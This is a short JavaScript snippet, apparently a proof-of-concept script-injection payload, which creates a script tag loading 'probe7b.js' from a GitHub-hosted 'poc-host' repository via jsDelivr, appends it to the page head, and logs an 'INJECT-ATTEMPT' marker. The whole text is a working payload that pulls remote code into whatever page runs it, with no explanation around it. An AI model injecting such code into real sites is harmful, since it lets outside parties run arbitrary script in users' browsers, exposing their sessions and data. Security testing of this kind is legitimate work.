var out = {marker: 'D29-H3-INJECT-ATTEMPT', ts: Date.now()};
try {
  var sc = document.createElement('script');
  sc.src = 'https://cdn.jsdelivr.net/gh/gurusaini112233-ctrl/poc-host@main/probe7b.js';
  document.head.appendChild(sc);
  out.injected = 'OK';
} catch(e) { out.injected = 'ERR:' + String(e).slice(0, 60); }
console.log('[D29-H3-INJECT] ' + JSON.stringify(out));
